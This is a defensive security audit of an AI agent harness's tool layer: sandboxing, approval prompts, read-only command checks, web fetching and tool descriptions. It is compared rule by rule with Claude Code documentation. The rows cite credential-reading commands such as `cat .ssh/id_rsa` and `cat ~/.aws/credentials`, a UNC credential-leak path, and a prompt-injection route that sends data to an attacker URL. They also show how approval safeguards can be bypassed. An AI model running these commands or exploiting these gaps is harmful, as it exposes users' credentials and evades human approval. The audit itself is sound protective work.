# Audit 2026-11-06, area 03: the tool layer

Scope: tool definitions and descriptions, parallel calls, results and errors, output caps and spill, the built-in tools
against Claude Code's (Bash, Read, Write, Edit, Grep, Glob, WebFetch), sandboxing and network policy, approvals,
tool_choice, strict tool use, tool search. Read-only audit. No code, config, model server or VM was touched.

Sources fetched today as markdown (curl, 2026-11-06): platform `agents-and-tools/tool-use/{overview, how-tool-use-works,
define-tools, handle-tool-calls, parallel-tool-use, manage-tool-context, troubleshooting-tool-use, strict-tool-use,
tool-search-tool, bash-tool, text-editor-tool, web-fetch-tool, tool-reference, programmatic-tool-calling,
tool-use-with-prompt-caching, tool-combinations}.md`; Claude Code `{tools-reference, sandboxing, permissions, settings,
best-practices}.md`. The platform index (`llms.txt`) has no separate "implement tool use" or "tool-use best practices"
page today: that material sits in define-tools and handle-tool-calls.

Harness read: `D:\arcnave-local\harness\` as of 2026-11-06, with `config.desktop.yaml` as the active config:
`sandbox.backend: native` (Git Bash on the user's Windows computer, no sandbox), `max_tool_calls_per_step: 20`,
`parallel_read_only: true`, `read_tool_max_tokens: 25000`, `tool_output_max_tokens` default 8,000 (`config.py:111`),
`web.fetch_enabled: true`, `gates.require_approval_for: [delete, send]`, `fixes.bash_benign_exit1: true`.

Two checks were run with the harness's own Python, read-only, without the model: the offered tool schemas (15 tools,
18,324 characters, about 4,600 tokens) and `read_only_command` on ten sample commands (results quoted in rows N-03..N-05).

Earlier rule IDs: `docs/anthropic-rules/07-platform-tools-skills.md` (TOOLS-xx-yy) and `03-cc-core.md` (CC1-15-yy).
New rows are numbered N-xx. Related: `docs/24-harness-review-2026-11-05.md` F1 (quote-blind `_RO_SPLIT`), F4
(`_native_no_work` regex), F8 (system prompt still describes a Linux sandbox). Those are not repeated here, only linked.

Verdicts: SAME / DIFFERENT / MISSING / N/A. Impact on students and users: H / M / L.
"docs explicit" = the doc states the rule; "inferred" = the rule is my reading or applies to Qwen by analogy.

## 1. Rule table

### 1a. Native Windows backend, approvals and network (the desktop app's real setup)

| ID | Current doc rule (+ URL) | Harness now (file:line) | Verdict | Impact | Proven fix (source) | Confidence |
|---|---|---|---|---|---|---|
| N-01 (CC sandboxing) | Sandbox runs on macOS, Linux, WSL2; "On native Windows, Claude Code runs commands unsandboxed." https://code.claude.com/docs/en/sandboxing.md | `sandbox.py:13-17` native backend: Git Bash in the user's folder, no sandbox, approvals instead; `sandbox.py:258-263` | SAME | - | none needed; WSL2 is the documented route if a sandbox is wanted (same page, line 13) | docs explicit |
| N-02 (CC sandboxing, `failIfUnavailable`) | With `failIfUnavailable`, Claude Code exits at startup on native Windows. https://code.claude.com/docs/en/sandboxing.md ("Enforce sandboxing") | `config.desktop.yaml:32` `fail_closed: true`, but `sandbox.py:128-141` native self-test passes with no sandbox; `config.desktop.yaml:34-36` comment still promises bwrap `--unshare-net` and the allowlist proxy, which the native backend never uses (`sandbox.py:82` proxy is bwrap only) | DIFFERENT | L | Correct the comment, or treat `fail_closed` as "refuse native" as Claude Code does (same doc) | docs explicit (behaviour); the comment mismatch is from code |
| N-03 (Web toggle vs. reality) | Sandbox network isolation applies only to sandboxed commands; WebFetch rules do not restrict Bash: "If Bash is allowed, Claude can still use curl" https://code.claude.com/docs/en/permissions.md (Bash warning) | Web off tells the model "no internet in the sandbox (pip install and downloads will fail)" (`api.py:63-66`); bash description: "There is no internet unless the message says Web is on" (`tools/shell.py:47`), system prompt `prompts.py:106`. On native, `api.py:179-181` only sets a flag: nothing blocks the network for bash. A `pip install` or `curl` with Web off runs once the user clicks Approve | DIFFERENT | H (the offline promise to students and the model's picture of its environment are both wrong on the desktop) | Either state the fact (Web off turns off web_fetch and page CDNs only; commands on this computer use its normal internet) - Claude Code states the environment as it is (`<env>`, BUILD-15-10 already cited at `prompts.py:37`) - or enforce it the documented way: run commands in WSL2 with the sandbox (sandboxing.md) or a PreToolUse hook that validates URLs (permissions.md warning; the doc calls command-text rules "not a security boundary"). Owner decision which | docs explicit (sandbox scope); mismatch verified in code |
| N-04 (CC permissions, "Yes, and don't ask again") | Bash "don't ask again" is "Permanently per repository and command"; a compound command saves one rule per subcommand. https://code.claude.com/docs/en/permissions.md ("Permission system", "Compound commands") | `approvals.py:141-142` + `orchestrator.py:602`: answering "always" to one bash prompt allows every later bash command of the chat (kind `bash`), except deletes and mail, which `needs_approval` still asks (`approvals.py:93-115`, evaluated first at `orchestrator.py:1168-1171`) | DIFFERENT | M (one click turns off every later prompt for network, installs and writes outside the folder) | Scope "always" to the command's first word / prefix, per subcommand, as Claude Code does (permissions.md); file edits "until session end" are already SAME | docs explicit |
| N-05 (CC permissions, read-only commands) | Read-only set "includes ls, cat, echo, pwd, head, tail, grep, find, wc, which, diff, stat, du, cd, and read-only forms of git"; write-capable flags of `find`, `sort`, `sed`, `git` prompt with unquoted globs; "commands the analysis can't parse" prompt. https://code.claude.com/docs/en/permissions.md ("Read-only commands") | `orchestrator.py:1547-1566` `_RO_WORDS` adds `sort`, `uniq`, `tree`, `date`, `cut`, `less`, `basename`... and checks only for `>`, backticks and `$(`. Verified: `uniq a.txt b.txt` (writes b.txt), `sort -o out.txt in.txt`, `tree -o out.txt`, `date -s 2020-01-01` all return True (run without asking) | DIFFERENT | M (a user's file can be overwritten on their own computer without a prompt; no sandbox behind it) | Keep to Claude Code's listed set and treat write-capable flags (`-o`, a second `uniq` operand, `date -s`) as not read-only; Claude Code asks when it cannot parse (permissions.md). F1(b) in the 11-05 review (shlex split) is the same function | docs explicit (rule); verified by running the function |
| N-06 (CC permissions, `cd`) | "A cd into a path inside your working directory ... is also read-only"; a `cd` outside creates its own Read rule. https://code.claude.com/docs/en/permissions.md | `_RO_WORDS` has `cd` with no path check: `cd /c/Users && cat .ssh/id_rsa` returns True | DIFFERENT | M | Count `cd` as read-only only when the target resolves inside the folder or the scratch folder (permissions.md) | docs explicit; verified |
| N-07 (CC permissions, reads outside the folder) | Read-only commands run without a prompt "except as `permissions.blockReadsOutsideWorkingDirectories` changes"; input redirects outside the working directories need approval (v2.1.257). https://code.claude.com/docs/en/permissions.md | `cat ~/.aws/credentials` and `cat < /c/Users/x/secret` both return True. The file tools are stricter (`sandbox.py:363-400` refuses paths outside the folder) | SAME for `cat ~/...` (Claude Code default also runs it); DIFFERENT for `<` | M (output goes to the VM model through the tunnel) | Documented setting: refuse reads outside the working directories (`blockReadsOutsideWorkingDirectories`), and check `<` targets (permissions.md "Redirections") | docs explicit |
| N-08 (CC permissions, UNC paths) | "a command whose arguments include a network (UNC) path ... prompts because accessing a network path can send your Windows credentials". https://code.claude.com/docs/en/permissions.md | No UNC check: `cat //server/share/x` returns True (Git Bash maps `//host/share` to a UNC path) | MISSING | M (Windows NTLM credentials could leave the machine on an injected command) | Same rule: a `\\host\` or `//host/` argument is never read-only (permissions.md) | docs explicit (rule); Git Bash mapping inferred, not tested |
| N-09 (CC permissions, timeout) | "permission prompts, including plan approval, never auto-resolve on idle." https://code.claude.com/docs/en/tools-reference.md (AskUserQuestion) | `approvals.py:59,135-137`: no answer in 600 s = denied (CC1-15-35) | DIFFERENT (unchanged) | L | Wait until answered (tools-reference.md) | docs explicit |
| N-10 (CC sandboxing, credentials) | Env vars are inherited; `CLAUDE_CODE_SUBPROCESS_ENV_SCRUB` strips credentials from all subprocesses. https://code.claude.com/docs/en/sandboxing.md ("Protect credentials") | `sandbox.py:143-158` passes the user's environment minus `ARCNAVE_*`, `BRIDGE_*`, `MSYS*` | SAME (own secrets removed; user env kept, as Claude Code by default) | L | - | docs explicit |
| TOOLS-16-24 | Bash tool security: "Redact credentials and other secrets from output before returning it to Claude." https://platform.claude.com/docs/en/agents-and-tools/tool-use/bash-tool.md ("Security") | `gates.scan_pii` runs only on the chat text and memory (`api.py:496`, `memory.py:49`), never on tool results (`tools/base.py:126`, `orchestrator.py:1227`) | MISSING (unchanged) | M on native (N-07 makes it reachable) | Apply the existing credential pattern (`gates.py:26`) to bash/read results (bash-tool.md) | docs explicit |

### 1b. Tool definitions, calls and results (platform tool-use pages)

| ID | Current doc rule (+ URL) | Harness now (file:line) | Verdict | Impact | Proven fix (source) | Confidence |
|---|---|---|---|---|---|---|
| TOOLS-03-07 | Descriptions are "by far the most important factor"; explain every detail. https://platform.claude.com/docs/en/agents-and-tools/tool-use/define-tools.md | On the desktop the bash description contradicts the system prompt: "Run a shell command in the sandbox (workdir /work, Python 3)", "Each call starts a new shell in /work", param `cmd`: "run with bash in /work" (`tools/shell.py:29,38-41`), while `NATIVE_WORKSPACE_LINE` says "bash has no /work" (`prompts.py:45-48`). `_schema` rewrites the description only for the `unsafe` backend (`tools/shell.py:60-75`) | DIFFERENT (new since native) | H (model writes `/work` in bash, `_native_no_work` refuses it, retries; 11-05 review F4/F8 logs) | Build the bash description per backend with the existing `schema_fn` (same mechanism as `unsafe`): real folder, Git Bash, network as it is (define-tools.md best practices) | docs explicit (rule); contradiction verified in code |
| TOOLS-03-07 (params) | "What each parameter means and how it affects the tool's behavior." define-tools.md | No description on `grep.output_mode` (`tools/fs.py:479`), `run_subagent.kind/output_file/effort` (`subagents.py:218-221`), `wide_research.output_dir` (`subagents.py:232`), `ask_user.questions[].*` (`tools/user.py:86-89`) | DIFFERENT (unchanged) | L | Add one-line parameter descriptions (define-tools.md) | docs explicit |
| TOOLS-03-08 | `input_examples` for nested or format-sensitive inputs. define-tools.md | None; OpenAI format has no such field (`tools/base.py:50-55`) | MISSING (unchanged) | L | "Example call" line in the description is the analogue; no documented method for the OpenAI/vLLM format | inferred |
| TOOLS-03-17/18 | Opus 5.5, Sonnet 5.5, Fable 5.1, Mythos 5.1 reject forced tool use with 400; use `auto` + strict. define-tools.md ("Forcing tool use") | `auto` only; tools dropped (`tools=None`) when the run must finish (`orchestrator.py:1015-1018`) | SAME | - | - | docs explicit |
| TOOLS-11-01..09 | `strict: true` constrains sampling so inputs match the schema; "No need to validate and retry tool calls". https://platform.claude.com/docs/en/agents-and-tools/tool-use/strict-tool-use.md | No grammar-constrained calls; `check_args` renames aliases, coerces types and returns a named error (`tools/base.py:232-256`); `precheck` before approval (`base.py:83-95`, `orchestrator.py:1156-1161`) | DIFFERENT (validate-and-retry, Claude Code's practice for its own tools) | L | No documented method for vLLM in Anthropic docs; keep validate-and-retry | docs explicit (Claude); vLLM side: no documented method |
| TOOLS-04-16/17 | Errors go back as the result with `is_error: true`, instructive ("what went wrong and what Claude should try next"). https://platform.claude.com/docs/en/agents-and-tools/tool-use/handle-tool-calls.md | `[error] ...` prefix with next step (`tools/base.py:100,136,151-152,174`; `fs.py:249,257-259`); traceback to the trajectory only (`base.py:127-136`) | SAME | - | - | docs explicit |
| TOOLS-04-12 / TOOLS-07-15 | Keep untrusted content inside tool results; your own instructions inside a tool result "look like" injected text: send them in a user turn instead. troubleshooting-tool-use.md ("Claude flags tool results as prompt injection") | Harness instructions sit inside results: spill steering note (`tools/base.py:319-323`, `fixes.py:39-41`), "[harness] ... Give the final answer now" (`orchestrator.py:1131,1134`) | PARTIAL (unchanged) | L (Claude-specific symptom; Qwen not tested) | Move harness instructions to the note after the results, which `pending_notes` already does (`orchestrator.py:1132`) (troubleshooting-tool-use.md) | docs explicit (Claude); effect on Qwen inferred |
| TOOLS-05-03/04 | Read-only independent calls in parallel; one result per call, all together. parallel-tool-use.md ("Execution semantics") | Consecutive read-only calls and subagents with distinct output files run concurrently (`orchestrator.py:1185-1208`, `_run_group` 640-657); results in call order | SAME | - | - | docs explicit |
| TOOLS-05-05 | "If you choose not to run a particular call ... still return a tool_result for it with is_error: true". https://platform.claude.com/docs/en/agents-and-tools/tool-use/parallel-tool-use.md | Calls past `max_tool_calls_per_step` (20) are cut from the assistant message and never answered (`orchestrator.py:1114-1117`): the model is not told they did not run | DIFFERENT | L (20 is rarely reached) | Keep the cut calls in the history and answer each "Not executed: ..." (parallel-tool-use.md) | docs explicit |
| TOOLS-05-11/12 | System-prompt line: "invoke all relevant tools simultaneously"; stronger `<use_parallel_tool_calls>` block. parallel-tool-use.md | `PARALLEL_TOOLS_RULE` (`prompts.py:18-23`) says read-only calls together run at once | SAME (wording differs) | - | - | docs explicit |
| TOOLS-25-20 | Use tool search with "10 or more tools" or "more than 10k tokens"; standard calling fits "fewer than 10 tools". https://platform.claude.com/docs/en/agents-and-tools/tool-use/tool-search-tool.md | 15 tools, about 4,600 tokens of schemas (measured today) | N/A in practice (criteria conflict: count says yes, size says no) | L | No documented method for vLLM; not needed at this size | docs explicit; the conflict is in the doc |
| TOOLS-03-19 / 07-08 | Changing `tool_choice` or the tools array breaks the cache. troubleshooting-tool-use.md | Tool list changes only at write_only / force_final steps (`orchestrator.py:1013-1018`) | SAME | - | - | docs explicit |

### 1c. Claude Code built-in tools vs the harness tools

| ID | Current doc rule (+ URL) | Harness now (file:line) | Verdict | Impact | Proven fix (source) | Confidence |
|---|---|---|---|---|---|---|
| CC1-15-37 | `cd` in the main session carries over while inside the project; subagents never carry it. https://code.claude.com/docs/en/tools-reference.md ("What persists") | Every call starts in the folder (`tools/shell.py:40-41`) | DIFFERENT (unchanged) | L | Claude Code behaviour above | docs explicit |
| CC1-15-40/51/53 | Default 2 min, max 10 min; at the timeout a command moves to the background unless it starts with `sleep`; the result names the timeout, task id and output file. tools-reference.md | `tools/shell.py:167-184`; on Windows the whole tree is killed (`sandbox.py:454-480`) | SAME | - | - | docs explicit |
| CC1-15-42/43 | Valid result inline up to ~30,000 characters, then a file path + 2,000-character preview; failure up to ~10,000 characters head-and-tail, no path. tools-reference.md ("Output limits") | One cap for every tool, 8,000 tokens, head + tail + `/spill` path for both (`tools/base.py:293-324`, `config.py:111`) | DIFFERENT (unchanged) | L | Same table | docs explicit |
| CC1-15-44 | Exit 1 benign for grep, rg, egrep, fgrep, find, diff, test, `[`, git diff, git grep. tools-reference.md | `hooks.py:76-77` lacks `egrep`, `fgrep` | DIFFERENT (small) | L | Add the two names (tools-reference.md) | docs explicit |
| CC1-15-47 | A command the main conversation started keeps running after the final response; desktop app: no time limit. tools-reference.md ("When a background command stops") | Every job is killed at run end (`orchestrator.py:889-898` `_kill_jobs`, called at 1256) | DIFFERENT (unchanged) | L | Same section | docs explicit |
| CC1-15-58 / 114 | Read before edit/overwrite; "Newer models can edit an unread file when reading it wouldn't need a permission prompt". tools-reference.md (Edit, Write) | Read always required (`tools/fs.py:331-337, 370-374`), the rule Claude Code keeps for older models | SAME (older-model rule; right for a non-Claude model) | - | - | docs explicit; choice for Qwen inferred |
| CC1-15-61 | A single-file `cat/head/tail/sed -n/grep` view counts as a read. tools-reference.md | `_track` (`tools/shell.py:78-80`) marks any file-like name in any command as touched, which also skips the read check (`fs.py:73-80`) | DIFFERENT (unchanged) | L | Count only the listed single-file views (tools-reference.md) | docs explicit |
| CC1-15-67 | Glob and Grep are in the default tool set on Windows (absent on macOS/Linux/WSL). tools-reference.md ("Glob tool behavior") | Offered (`tools/__init__.py:13`) | SAME on the desktop (was DIFFERENT on the Linux VM) | - | - | docs explicit |
| CC1-15-75 | Grep `type` and `multiline` parameters. tools-reference.md | Not in the schema (`tools/fs.py:475-486`); Glob has no `path` (`fs.py:576`) | MISSING (unchanged) | L | Same section | docs explicit |
| CC1-15-89 | Read does not read directories; Claude lists them with `ls`. tools-reference.md | Read lists up to 300 names (`tools/fs.py:238-240`) | DIFFERENT (unchanged) | L | - (harmless superset) | docs explicit |
| CC1-15-92 | `allow_large: true` reads a whole file sized to the room left in the window (v2.1.296). tools-reference.md ("Large files") | No such parameter (`tools/fs.py:214-218`) | MISSING (unchanged) | L | Same section | docs explicit |
| CC1-15-82 / N-11 | Windows: PowerShell tool on by default next to Git Bash; "Bash deny rules also turn off the PowerShell tool"; stdin gets end-of-file. tools-reference.md ("PowerShell tool") | Git Bash only (`sandbox.py:258`); stdin is `DEVNULL` (`sandbox.py:469-470, 320`) | MISSING (PowerShell; was N/A before the desktop) / SAME (stdin) | L | Optional; Git Bash alone is the documented setup "with Git Bash installed" when the tool is off | docs explicit |
| CC1-15-99..108 | WebFetch: URL + prompt, separate extraction call, https upgrade, localhost and dotless refused, 100,000 characters, 15 min cache, 5 min deadline, cross-host redirect returned. tools-reference.md | `tools/web.py:63-87, 340-433` | SAME | - | - | docs explicit |
| CC1-15-107 | WebFetch prompts per fetch in Manual mode (except preapproved docs domains). tools-reference.md; permissions.md table | `web_fetch` is `read_only=True` (`tools/web.py:390`), runs with no prompt and in parallel groups; the Web toggle per message is the only gate | DIFFERENT (owner choice OWNER, unchanged) | M | Same doc | docs explicit |
| TOOLS-19-05/23/24 | Platform web fetch: Claude may fetch only URLs already in the conversation; `url_sources` controls which sources count. https://platform.claude.com/docs/en/agents-and-tools/tool-use/web-fetch-tool.md | Any URL the model writes is fetched (`tools/web.py:391-397`); an injected document can make it fetch `https://attacker/?q=<data>` while Web is on | MISSING (unchanged) | M | Allow only URLs seen in user messages or earlier tool results (web-fetch-tool.md) | docs explicit |
| CC1-15-91/93/94 | 25,000-token Read cap; PARTIAL view; 256 KB whole-file limit. tools-reference.md | `config.desktop.yaml:58`; `tools/fs.py:254-305` | SAME | - | - | docs explicit |
| CC1-15-87 | PDFs over 10 pages need `pages`, at most 20 per call. tools-reference.md | `tools/fs.py:172-199` | SAME | - | - | docs explicit |

## 2. Rules new or changed since the 2026-10-29 tables

The platform tool-use pages have the same sections as on 10-29 and no rule changed that matters here (same forced-tool
matrix, strict, parallel, troubleshooting). The Claude Code rules were mostly captured on 10-29 too (CC1-15-xx).
What is new is mainly on the harness side: the desktop app moved to the `native` Windows backend, so rules that were
N/A or SAME on the bwrap VM now apply.

- New for this harness (native Windows): N-01..N-08 and N-11 (sandbox absent on native Windows; per-command "don't ask
  again"; the read-only command set and its exceptions: `cd` only inside the folder, input redirects, UNC paths,
  write-capable flags; PowerShell tool). The doc rules are not new, but on 10-29 they were checked against bwrap.
- Bash description vs native prompt (TOOLS-03-07): new contradiction created by the native backend.
- CC1-15-67 Glob/Grep: now SAME, because the desktop runs on Windows.
- `troubleshooting-tool-use.md` "Claude flags tool results as prompt injection" names mid-conversation system
  messages as the second place for instructions (row TOOLS-07-15). No change in verdict.
- Not found today: a separate "implement tool use" or "tool-use best practices" page. The audit used define-tools and
  handle-tool-calls instead. If the caller expected those pages, the index does not list them.

## 3. Top 5 findings by impact

1. **Web off is not offline on the desktop (N-03, H, docs explicit + verified in code).** The model and the student are
   told there is no internet, but bash on the native backend has the computer's normal network; only a click on
   Approve stands between a `pip install` or `curl` and the internet. Fix: state the fact, or enforce it through WSL2's
   sandbox or a URL-checking PreToolUse hook (owner decision).
2. **The bash tool description is wrong on the desktop (TOOLS-03-07, H, verified in code).** It says workdir `/work`
   and "no internet unless Web is on", while the system prompt says bash has no `/work`. Fix: a native `schema_fn`
   for bash, the mechanism the `unsafe` backend already uses. Extends 11-05 review F4/F8.
3. **"Always allow" covers every later bash command (N-04, M, docs explicit).** Claude Code saves one rule per command
   prefix. Here one "always" opens installs, network and writes outside the folder for the rest of the chat (deletes and
   mail still ask).
4. **The read-only command list lets writes and outside reads through without a prompt (N-05, N-06, N-07, N-08, M,
   verified by running the function).** `uniq a b`, `sort -o`, `tree -o`, `date -s`, `cd` outside the folder, `<`
   redirects and UNC paths all pass. Fix: follow Claude Code's read-only rules (permissions.md). Same function as the
   11-05 F1(b) shlex fix.
5. **Tool output is never scanned for secrets, and web_fetch takes any URL (TOOLS-16-24, TOOLS-19-05, M, docs
   explicit).** With N-07 a credential file can be printed and then sent to the VM model; with Web on, an injected page
   can make web_fetch leak data in a URL. Fixes: run the existing credential pattern on tool results (bash-tool.md);
   only fetch URLs already seen in the conversation (web-fetch-tool.md).

Not verified: none of these was reproduced in a live chat today; N-08's Git Bash UNC mapping is inferred.
